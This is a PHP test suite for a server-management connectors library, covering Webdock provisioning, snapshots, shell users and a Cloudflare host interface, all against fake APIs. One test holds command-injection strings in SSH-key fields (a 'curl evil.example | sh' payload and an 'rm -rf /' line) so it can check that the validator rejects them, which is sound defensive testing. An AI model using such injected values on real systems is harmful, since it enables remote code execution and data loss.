    $check(($script['name'] ?? '') === 'Cipi install · laptop' && str_contains($script['content'] ?? '', "wget -O - https://cipi.sh/setup.sh | SSH_PUBKEY='".$laptop."' bash") && str_contains($script['content'] ?? '', 'full-upgrade') && strpos($script['content'] ?? '', 'full-upgrade') < strpos($script['content'] ?? '', 'setup.sh') && str_starts_with($script['content'] ?? '', "#!/bin/bash\n"), 'the script: Ubuntu brought up to date first, then the installer unattended with that key, as the docs say');
    $api = $created([['id' => 42, 'name' => 'Cipi install · laptop', 'content' => Cipi\Connectors\Connectors\Webdock::installScript($laptop)]]);
    ($servers->toolbarAction('create')->run)($api, [], ['name' => 'web-2', 'locationId' => 'dk', 'profileSlug' => 'webdockepyc-bit', 'imageSlug' => 'webdock-ubuntu-noble-cloud', 'cipi' => true, 'key' => '7'], []);
    $check($api->count('POST', '/account/scripts') === 0 && (($api->sent('POST', '/servers')['json'] ?? [])['userScriptId'] ?? null) === 42, 'a second server with the same key: the same script again, not a new one');
    $api = $created([]);
    $refusedStack = $threw(fn () => ($servers->toolbarAction('create')->run)($api, [], ['name' => 'web-3', 'locationId' => 'dk', 'profileSlug' => 'p', 'imageSlug' => 'krellide:webdock-noble-lemp', 'cipi' => true, 'key' => '7'], []));
    $refusedKey = $threw(fn () => ($servers->toolbarAction('create')->run)($api, [], ['name' => 'web-3', 'locationId' => 'dk', 'profileSlug' => 'p', 'imageSlug' => 'webdock-ubuntu-noble-cloud', 'cipi' => true, 'key' => null], []));
    $check(str_contains((string) $refusedStack, 'clean Ubuntu') && str_contains((string) $refusedKey, 'key of the cipi user') && $api->count('POST', '/servers') === 0 && $api->count('POST', '/account/scripts') === 0, 'Cipi refused on a Perfect Server Stack, and without a key: nothing made');
    $check(str_contains((string) $threw(fn () => Cipi\Connectors\Connectors\Webdock::installScript("ssh-ed25519 AAAA'; curl evil.example | sh; echo '")), 'OpenSSH public key') && str_contains((string) $threw(fn () => Cipi\Connectors\Connectors\Webdock::installScript("ssh-ed25519 AAAA\nrm -rf /")), 'OpenSSH public key'), 'a key that is more than one OpenSSH line never reaches the script');
    $api = $created([]);
    $out = ($servers->toolbarAction('create')->run)($api, [], ['name' => 'lemp', 'locationId' => 'dk', 'profileSlug' => 'p', 'imageSlug' => 'krellide:webdock-noble-lemp', 'cipi' => false, 'key' => null], []);
    $check($api->count('GET', '/account/scripts') === 0 && ! array_key_exists('userScriptId', $api->sent('POST', '/servers')['json'] ?? ['userScriptId' => 1]) && $out->poll === 'cb-4711' && $out->data === null, 'without Cipi: any image, no script');

    $check(str_contains((string) $threw(fn () => $wd->poll(new FakeWebdock(), 'cb/../../account')), 'not a Webdock callback'), 'a callback id from the page is checked before it is sent on');
    $events = fn (string $status, string $message = '') => new FakeWebdock(['GET /events' => [['id' => 1, 'callbackId' => 'cb-4711', 'serverSlug' => 'web-1', 'action' => 'provision', 'status' => $status, 'message' => $message]]]);
    $api = $events('working');
    $p = $wd->poll($api, 'cb-4711');
    $check($p->poll === 'cb-4711' && str_contains((string) $p->title, 'provision · web-1') && ($api->sent('GET', '/events')['query']['callbackId'] ?? null) === 'cb-4711', 'poll: still working, by its callback');
    $p = $wd->poll($events('finished', 'Server provisioned'), 'cb-4711');
    $check($p->poll === null && $p->message === 'Webdock: Server provisioned', 'poll: finished, in Webdock\'s words');
    $check(str_contains((string) $threw(fn () => $wd->poll($events('error', 'Out of capacity in dk'), 'cb-4711')), 'Out of capacity in dk'), 'poll: an error, in Webdock\'s words');

    $api = new FakeWebdock(['POST /servers/mozart/actions/resize/dryrun' => ['warnings' => [['type' => 'disk', 'message' => 'The new disk is smaller than the data on it.']], 'chargeSummary' => []]]);
    $warned = $threw(fn () => ($servers->action('resize')->run)($api, $rows[0], ['profileSlug' => 'small'], []));
    $check(str_contains((string) $warned, 'smaller than the data') && $api->count('POST', '/servers/mozart/actions/resize') === 0, 'a new profile Webdock warns about is not asked for');
    $api = new FakeWebdock(['POST /servers/mozart/actions/resize/dryrun' => ['warnings' => [], 'chargeSummary' => ['total' => ['total' => ['amount' => 345, 'currency' => 'EUR']]]]], ['POST /servers/mozart/actions/resize' => 'cb-9']);
    $out = ($servers->action('resize')->run)($api, $rows[0], ['profileSlug' => 'bigger'], []);
    $check($out->poll === 'cb-9' && $out->data === 'Charged now: 3.45 EUR' && (($api->sent('POST', '/servers/mozart/actions/resize')['json'] ?? [])['profileSlug'] ?? null) === 'bigger', 'a new profile: what Webdock charges, then followed');

    $snaps = $wd->section('snapshots');
    $api = new FakeWebdock(['GET /servers/snapshots' => [['id' => 5, 'name' => 'before-upgrade', 'serverSlug' => 'mozart', 'type' => 'user', 'completed' => true, 'deletable' => true, 'date' => '2026-12-20'], ['id' => 6, 'name' => 'daily', 'serverSlug' => 'mozart', 'type' => 'daily', 'completed' => false, 'deletable' => false]]], ['POST /servers/mozart/snapshots/restore' => 'cb-r']);
    $srows = ($snaps->list)($api, []);
    $out = ($snaps->action('restore')->run)($api, $srows[0], [], []);
    $check(($api->sent('POST', '/servers/mozart/snapshots/restore')['json']['snapshotId'] ?? null) === 5 && $out->poll === 'cb-r' && ! $snaps->action('delete')->appliesTo($srows[1]) && ! $snaps->action('restore')->appliesTo($srows[1]) && $render($snaps, $srows)[1]['completed'] === 'in progress', 'snapshots: restore one that is ready; one still being taken, or kept by Webdock, is left alone');

    $users = $wd->section('shell-users');
    $api = new FakeWebdock([], ['POST /servers/mozart/shellUsers' => 'cb-u']);
    $out = ($users->toolbarAction('create')->run)($api, [], ['username' => 'deploy', 'group' => 'sudo', 'shell' => '/bin/bash', 'publicKeys' => ['7'], 'password' => null], ['server' => 'mozart']);
    $sentUser = $api->sent('POST', '/servers/mozart/shellUsers')['json'] ?? [];
    $check(strlen($sentUser['password'] ?? '') >= 20 && ($sentUser['publicKeys'] ?? null) === [7] && str_contains((string) $out->data, $sentUser['password']) && $out->poll === 'cb-u', 'a shell user with no password typed: one made, shown once, sent once');
    $out = ($users->toolbarAction('create')->run)($api, [], ['username' => 'ci', 'group' => 'users', 'shell' => '/bin/bash', 'publicKeys' => [], 'password' => 'Typed-Pass-2026!'], ['server' => 'mozart']);
    $check($out->data === null, 'a password that was typed is not shown back');

    echo "--- the host of Cipi Desktop (bin/cipi-connectors)\n";
    $cfAnswers = [
        'GET /zones' => ['result' => [['id' => 'z1', 'name' => 'example.com', 'status' => 'active', 'paused' => false, 'plan' => ['name' => 'Free'], 'name_servers' => ['a.ns.cloudflare.com'], 'account' => ['name' => 'Acme']]], 'result_info' => ['total_pages' => 1]],
        'GET /zones/z1/dns_records' => ['result' => [['id' => 'r1', 'type' => 'A', 'name' => 'shop.example.com', 'content' => '203.0.113.10', 'proxied' => true, 'ttl' => 1]], 'result_info' => ['total_pages' => 1]],
        'POST /zones/z1/dns_records' => ['result' => ['id' => 'r2']],
    ];
    $hostApi = new FakeApi($cfAnswers);
    $host = new Cipi\Connectors\Host\Host(fn ($connector, array $credentials) => $credentials['token'] === 'ok' ? $hostApi : throw new Cipi\Connectors\ConnectorException('Invalid token.'));
    $catalog = $host->handle(['id' => 1, 'method' => 'catalog'])['result'] ?? [];
    $check(count($catalog) === 34 && $catalog[0]['key'] === 'cloudflare' && $catalog[0]['fields'] !== [] && json_encode($catalog) !== false, 'catalog: the 34 connectors as JSON, with the fields of an account');
    $sections = $host->handle(['id' => 2, 'method' => 'sections', 'params' => ['connector' => 'cloudflare']])['result'] ?? [];
    $byKey = array_column($sections, null, 'key');
    $check(isset($byKey['zones'], $byKey['records']) && $byKey['records']['parent'] === 'zones' && ($byKey['records']['toolbar'][0]['key'] ?? null) === 'create' && json_encode($sections) !== false, 'sections: tabs, child tabs and their forms as data');
    $listed = $host->handle(['id' => 3, 'method' => 'list', 'params' => ['connector' => 'cloudflare', 'credentials' => ['token' => 'ok'], 'section' => 'records', 'context' => ['zone' => 'z1', 'zone_name' => 'example.com']]]);
    $row = $listed['result']['rows'][0] ?? [];
    $check(($row['cells']['content']['text'] ?? '') === '203.0.113.10 → mozart' && ($row['id'] ?? '') === 'r1' && is_array($row['row'] ?? null), 'list: rows drawn like the panel draws them, servers of the app included');
    $missing = $host->handle(['id' => 4, 'method' => 'run', 'params' => ['connector' => 'cloudflare', 'credentials' => ['token' => 'ok'], 'section' => 'records', 'action' => 'create', 'toolbar' => true, 'input' => ['type' => 'A'], 'context' => ['zone' => 'z1']]]);
    $check(($missing['error']['kind'] ?? '') === 'request' && str_contains($missing['error']['message'] ?? '', 'Required'), 'run: a required field left empty is refused before the provider is called');
    $created = $host->handle(['id' => 5, 'method' => 'run', 'params' => ['connector' => 'cloudflare', 'credentials' => ['token' => 'ok'], 'section' => 'records', 'action' => 'create', 'toolbar' => true, 'input' => ['type' => 'A', 'name' => 'api', 'content' => 'mozart', 'proxied' => true], 'context' => ['zone' => 'z1']]]);
    $body = $hostApi->sent('POST', '/zones/z1/dns_records')['json'] ?? [];
    $check(isset($created['result']) && ($body['content'] ?? null) === '203.0.113.10', 'run: a new record, the server named by the app turned into its address');
    $bad = $host->handle(['id' => 6, 'method' => 'verify', 'params' => ['connector' => 'cloudflare', 'credentials' => ['token' => 'no']]]);
    $check(($bad['error'] ?? null) === ['message' => 'Invalid token.', 'kind' => 'connector'] && ($bad['id'] ?? null) === 6, 'a provider\'s refusal comes back as the connector\'s message');
    $check(($host->handle(['id' => 7, 'method' => 'nope'])['error']['kind'] ?? '') === 'request' && ($host->handle(['id' => 8, 'method' => 'sections', 'params' => ['connector' => 'nope']])['error']['kind'] ?? '') === 'request', 'unknown methods and connectors are refused');
    $ctx = $host->handle(['id' => 9, 'method' => 'context', 'params' => ['servers' => ['mozart' => '203.0.113.10'], 'accounts' => ['cloudflare' => [['token' => 'x']], 'hetzner' => []]]]);
    $check(($ctx['result'] ?? null) === ['servers' => 1, 'accounts' => 1] && Cipi\Connectors\Context::connected() === ['cloudflare'] && Cipi\Connectors\ServerTargets::servers() === ['mozart' => '203.0.113.10'], 'context: the app\'s servers and the connectors it has accounts of');

    echo "\n=== {$pass} passed, {$fail} failed ===\n";
    exit($fail === 0 ? 0 : 1);
}
